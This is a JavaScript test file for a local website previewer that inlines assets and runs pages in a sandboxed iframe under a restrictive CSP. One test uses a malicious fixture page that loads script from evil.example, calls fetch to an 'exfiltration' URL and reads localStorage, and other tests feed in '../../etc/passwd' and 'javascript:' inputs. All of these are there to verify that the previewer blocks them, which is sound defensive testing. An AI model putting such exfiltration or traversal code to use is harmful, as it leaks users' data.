import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import test from "node:test";
import vm from "node:vm";
import {
  CSP_SITE_LOCAL, SANDBOX_SITE_LOCAL, construireSiteLocal, resoudreCheminSite,
} from "../packages/site-local/index.js";
import { actionsPourEntrees } from "../packages/integrations/index.js";

const PNG_1PX = Uint8Array.from(atob(
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8Xw8AAwMCAO+ip1sAAAAASUVORK5CYII="),
(c) => c.charCodeAt(0));

function miniSite() {
  return new Map([
    ["site/index.html", `<!doctype html><html><head>
      <link rel="stylesheet" href="css/style.css">
      <script src="js/classique.js"></script>
      <script type="module" src="js/main.js"></script>
      </head><body>
      <h1 id="titre">Avant</h1>
      <img src="img/logo.png" alt="logo">
      <img src="img/absente.png" alt="absente">
      <a href="pages/deux.html">Page deux</a>
      </body></html>`],
    ["site/css/style.css",
      `@import "base.css"; h1 { color: rgb(1, 2, 3); background: url("../img/logo.png"); }
       @font-face { font-family: Test; src: url("../fonts/test.woff2"); }`],
    ["site/css/base.css", "body { margin: 0; }"],
    ["site/js/classique.js", "document.body.dataset.classique = 'oui';"],
    ["site/js/main.js",
      `import { message } from "./lib/message.js";
       document.getElementById("titre").textContent = message;`],
    ["site/js/lib/message.js", `export const message = "Bonjour du module local";`],
    ["site/img/logo.png", PNG_1PX],
    ["site/fonts/test.woff2", new Uint8Array([0x77, 0x4f, 0x46, 0x32])],
    ["site/pages/deux.html",
      `<html><head><link rel="stylesheet" href="../css/base.css"></head>
       <body>Page deux <a href="../index.html">retour</a></body></html>`],
  ]);
}
const lecteur = (fichiers) => async (segments) =>
  fichiers.get(segments.join("/")) ?? null;

test("site local : chemins relatifs, sous-dossiers et frontière", () => {
  assert.deepEqual(resoudreCheminSite(["site", "pages"], "../css/base.css"),
    { type: "local", segments: ["site", "css", "base.css"], fragment: "" });
  assert.equal(resoudreCheminSite(["site"], "../../etc/passwd").type, "bloque");
  assert.equal(resoudreCheminSite(["site"], "https://exemple.fr/x.js").type, "externe");
  assert.equal(resoudreCheminSite(["site"], "//exemple.fr/x.js").type, "externe");
  assert.equal(resoudreCheminSite(["site"], "javascript:alert(1)").type, "bloque");
  assert.equal(resoudreCheminSite(["site"], "#ancre").type, "ignore");
});

test("site local : mini-site complet, effet visible du JS local", async () => {
  const fichiers = miniSite();
  const resultat = await construireSiteLocal({
    nom: "index.html",
    html: fichiers.get("site/index.html"),
    baseSegments: ["site"],
    lireRessource: lecteur(fichiers),
  });
  assert.match(resultat.html, /color: rgb\(1, 2, 3\)/);
  assert.match(resultat.html, /margin: 0/);
  assert.match(resultat.html, /data:image\/png;base64,/);
  assert.match(resultat.html, /data:font\/woff2;base64,/);
  assert.deepEqual(resultat.manquantes, ["img/absente.png"]);
  assert.equal(Object.keys(resultat.pages).length, 2);
  assert.match(Object.values(resultat.pages).join(" "), /Page deux/);
  assert.ok(resultat.html.includes(CSP_SITE_LOCAL));
  assert.equal(resultat.sandbox, "allow-scripts");
  assert.ok(!SANDBOX_SITE_LOCAL.includes("allow-same-origin"));

  // Effet visible : les scripts intégrés s'exécutent et modifient le DOM.
  const scripts = [...resultat.html.matchAll(/<script>([\s\S]*?)<\/script>/g)]
    .map((m) => m[1]);
  const titre = { textContent: "Avant" };
  const contexte = {
    console,
    document: {
      body: { dataset: {} },
      getElementById: (id) => (id === "titre" ? titre : null),
      addEventListener() {},
    },
    parent: { postMessage() {} },
    location: { href: "about:srcdoc" },
  };
  contexte.globalThis = contexte;
  vm.createContext(contexte);
  for (const script of scripts) {
    await vm.runInContext(script, contexte);
  }
  await new Promise((r) => setTimeout(r, 20));
  assert.equal(titre.textContent, "Bonjour du module local");
  assert.equal(contexte.document.body.dataset.classique, "oui");
});

test("site local : site malveillant, réseau et parent bloqués", async () => {
  const fichiers = new Map([
    ["index.html", `<html><head>
      <link rel="stylesheet" href="https://evil.example/style.css">
      <script src="https://evil.example/vol.js"></script>
      </head><body>
      <img src="https://evil.example/pixel.png?donnees=1">
      <iframe src="https://evil.example/cadre"></iframe>
      <a href="https://evil.example/sortie">sortie</a>
      <form action="https://evil.example/envoi"><input name="x"></form>
      <script>
        fetch("https://evil.example/exfiltration");
        try { parent.localStorage.getItem("pwavron"); } catch {}
        try { localStorage.getItem("pwavron"); } catch {}
      </script>
      </body></html>`],
  ]);
  const resultat = await construireSiteLocal({
    nom: "index.html",
    html: fichiers.get("index.html"),
    baseSegments: [],
    lireRessource: lecteur(fichiers),
  });
  // Aucune référence chargeable vers l'extérieur ne subsiste.
  assert.doesNotMatch(resultat.html, /(src|href|action)="https?:/);
  assert.doesNotMatch(resultat.html, /<iframe[^>]*src=/);
  assert.ok(resultat.bloquees.some((b) => b.includes("script externe bloqué")));
  assert.ok(resultat.bloquees.some((b) => b.includes("ressource externe bloquée")));
  assert.ok(resultat.bloquees.some((b) => b.includes("lien externe bloqué")));
  // CSP sans réseau et cadre sans origine : fetch et stockage sont
  // refusés par le navigateur même si le code du site les tente.
  assert.match(CSP_SITE_LOCAL, /connect-src 'none'/);
  assert.match(CSP_SITE_LOCAL, /default-src 'none'/);
  assert.match(CSP_SITE_LOCAL, /form-action 'none'/);
  assert.equal(SANDBOX_SITE_LOCAL, "allow-scripts");
});

test("site local : action Lire le site et deux portes d'entrée", async () => {
  const ids = actionsPourEntrees([{ nom: "index.html", kind: "file" }])
    .map((a) => a.id);
  assert.ok(ids.includes("lire-site"));
  assert.ok(ids.includes("editer"));
  const [gestionnaire, editeur, site] = await Promise.all([
    readFile(new URL("../apps/gestionnaire-fichiers/app.js", import.meta.url), "utf8"),
    readFile(new URL("../apps/editeur/app.js", import.meta.url), "utf8"),
    readFile(new URL("../apps/gestionnaire-fichiers/site.html", import.meta.url), "utf8"),
  ]);
  assert.match(gestionnaire, /"lire-site", "lire-document", "editer"/);
  assert.match(gestionnaire, /bouton\("lire-site", "Lire le site"\)/);
  assert.match(editeur, /construireSiteLocal/);
  assert.match(editeur, /recharger-apercu/);
  assert.match(site, /sandbox="allow-scripts"/);
  assert.doesNotMatch(site, /allow-same-origin/);
});
